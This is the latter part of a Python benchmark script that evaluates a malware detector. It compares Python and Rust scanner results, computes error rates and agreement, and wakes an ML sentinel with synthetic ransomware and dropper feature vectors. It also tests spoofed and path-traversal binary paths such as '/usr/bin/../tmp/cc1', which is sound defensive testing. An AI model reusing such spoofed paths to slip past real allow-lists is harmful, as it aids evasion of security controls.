            idx_trel = hdr.index("t_rel_s")
            ch_start = len(hdr) - 16
            for row in reader:
                if row[idx_split] == "test":
                    continue  # Strict TESSERACT holdout!
                phase = row[idx_phase]
                feats = [float(x) for x in row[ch_start:]]
                t_rel = float(row[idx_trel])
                lin = f"{row[idx_pid]}:{row[idx_comm]}"
                dt = 2.0
                if supports_obs_ts:
                    res = sentinel.observe(lin, feats, dt, obs_ts=t_rel)
                else:
                    res = sentinel.observe(lin, feats, dt)
                last_ts_by_lin[lin] = t_rel
                total += 1
                if res.recommended_level >= 1:
                    m1_alerts += 1
                if res.recommended_level >= 2:
                    m2_alerts += 1
                if phase in target_phases:
                    p02_08_total += 1
                    if res.skipped_quiescent:
                        p02_08_skip += 1
                if phase in cooldown_phases:
                    p11_12_max_norm = max(p11_12_max_norm, float(res.state_norm))

    # Synthetic attack wake check: ransomware burst (unverified origin + rename + entropy)
    atk_sentinel = hearth_immune_ml.LiquidImmuneSentinel()
    ransom_vec = [0.0, 1.0, 0.0, 0.25, 0.0, 0.5, 0.0, 0.8, 0.9, 0.0, 0.2, 0.5, 0.9, 0.9, 0.0, 0.0]
    ransom_woke = False
    for i in range(6):
        r = atk_sentinel.observe("9999:evil", ransom_vec, 2.0)
        if not r.skipped_quiescent:
            ransom_woke = True
    # Dropper wake check
    drop_vec = [1.0, 1.0, 0.0, 0.5, 1.0, 1.0, 1.0, 0.4, 0.4, 0.5, 0.2, 0.8, 0.0, 0.0, 0.8, 0.5]
    drop_r = atk_sentinel.observe("9998:drop", drop_vec, 2.0)

    roles = {
        "dpkg-query": hearth_mesh_rules.classify_verified_benign_role("/usr/bin/dpkg-query"),
        "cc1": hearth_mesh_rules.classify_verified_benign_role("/usr/lib/gcc/x86_64-linux-gnu/14/cc1"),
        "cc1plus": hearth_mesh_rules.classify_verified_benign_role("/usr/lib/gcc/x86_64-linux-gnu/14/cc1plus"),
        "collect2": hearth_mesh_rules.classify_verified_benign_role("/usr/lib/gcc/x86_64-linux-gnu/14/collect2"),
        "as": hearth_mesh_rules.classify_verified_benign_role("/usr/bin/as"),
        "ar": hearth_mesh_rules.classify_verified_benign_role("/usr/bin/ar"),
        "ranlib": hearth_mesh_rules.classify_verified_benign_role("/usr/bin/ranlib"),
        "tmp_spoof": hearth_mesh_rules.classify_verified_benign_role("/tmp/dpkg-query"),
        "traversal_spoof": hearth_mesh_rules.classify_verified_benign_role("/usr/bin/../tmp/cc1"),
    }
    return {
        "available": True,
        "supports_obs_ts": supports_obs_ts,
        "samples_trainval": total,
        "m1_alerts": m1_alerts,
        "m2_alerts": m2_alerts,
        "p02_03_08_calm_skip_pct": round(100.0 * p02_08_skip / max(1, p02_08_total), 2),
        "p11_12_max_state_norm": round(p11_12_max_norm, 4),
        "synthetic_ransomware_woke": ransom_woke,
        "synthetic_dropper_woke": not drop_r.skipped_quiescent,
        "roles": roles,
    }


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--probe-cli", default=str(DEFAULT_PROBE_CLI))
    ap.add_argument("--out-json", default="")
    ap.add_argument("--skip-ambient", action="store_true")
    args = ap.parse_args()

    benign, offensive, stress = build_static_fixtures()
    all_items = benign + offensive + stress

    py_res: dict[str, dict[str, Any]] = {}
    py_lat: dict[str, float] = {}
    for item in all_items:
        t0 = time.perf_counter()
        res = hearthprobe.scan_bytes(item["rel"], item["data"])
        dt_ms = (time.perf_counter() - t0) * 1000.0
        py_res[item["id"]] = res
        py_lat[item["id"]] = dt_ms

    with tempfile.TemporaryDirectory(prefix="ra1_bench_") as td:
        rs_res = _run_rust_cli(pathlib.Path(args.probe_cli), all_items, pathlib.Path(td))

    # Summarize benign & offensive
    b_py_fp, b_rs_fp = [], []
    o_py_fn, o_rs_fn = [], []
    both = py_only = rs_only = neither = 0
    for item in benign:
        iid = item["id"]
        pf = _py_flagged(py_res[iid])
        rf = _rs_flagged(rs_res[iid]) if iid in rs_res else False
        if pf:
            b_py_fp.append((iid, _py_codes(py_res[iid])))
        if rf:
            b_rs_fp.append((iid, _rs_codes(rs_res[iid])))
        if iid in rs_res:
            if pf and rf: both += 1
            elif pf: py_only += 1
            elif rf: rs_only += 1
            else: neither += 1
    for item in offensive:
        iid = item["id"]
        pf = _py_flagged(py_res[iid])
        rf = _rs_flagged(rs_res[iid]) if iid in rs_res else False
        if not pf:
            o_py_fn.append(iid)
        if not rf and iid in rs_res:
            o_rs_fn.append(iid)
        if iid in rs_res:
            if pf and rf: both += 1
            elif pf: py_only += 1
            elif rf: rs_only += 1
            else: neither += 1

    kappa_val = al_stats.cohens_kappa([[both, py_only], [rs_only, neither]]) if rs_res else 0.0
    py_stress_ms = sorted(py_lat[i["id"]] for i in stress)
    rs_stress_ms = sorted(float(rs_res[i["id"]].get("elapsed_ms", 0.0) or 0.0) for i in stress if i["id"] in rs_res)

    deep = run_deep_suite()
    ambient = {"skipped": True} if args.skip_ambient else run_ambient_replay()

    n_b = len(benign)
    n_o = len(offensive)
    summary = {
        "py_benign_fp": len(b_py_fp),
        "py_benign_n": n_b,
        "py_benign_fpr_ci": al_stats.clopper_pearson_ci(len(b_py_fp), n_b),
        "rs_benign_fp": len(b_rs_fp),
        "rs_benign_n": n_b,
        "rs_benign_fpr_ci": al_stats.clopper_pearson_ci(len(b_rs_fp), n_b),
        "py_off_tp": n_o - len(o_py_fn),
        "py_off_n": n_o,
        "rs_off_tp": n_o - len(o_rs_fn) if rs_res else 0,
        "rs_off_n": n_o if rs_res else 0,
        "kappa": round(float(kappa_val), 4),
        "parity_matrix": {"both": both, "py_only": py_only, "rs_only": rs_only, "neither": neither},
        "py_stress_max_ms": round(max(py_stress_ms), 2) if py_stress_ms else 0.0,
        "py_stress_detail_ms": {i["id"]: round(py_lat[i["id"]], 2) for i in stress},
        "rs_stress_detail_ms": {i["id"]: round(float(rs_res[i["id"]].get("elapsed_ms", 0.0) or 0.0), 2) for i in stress if i["id"] in rs_res},
        "benign_py_fps": b_py_fp,
        "benign_rs_fps": b_rs_fp,
        "offensive_py_fns": o_py_fn,
        "offensive_rs_fns": o_rs_fn,
        "deep": deep,
        "ambient": ambient,
    }
    text = json.dumps(summary, indent=2)
    if args.out_json:
        pathlib.Path(args.out_json).parent.mkdir(parents=True, exist_ok=True)
        pathlib.Path(args.out_json).write_text(text + "\n", encoding="utf-8")
    print(text)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
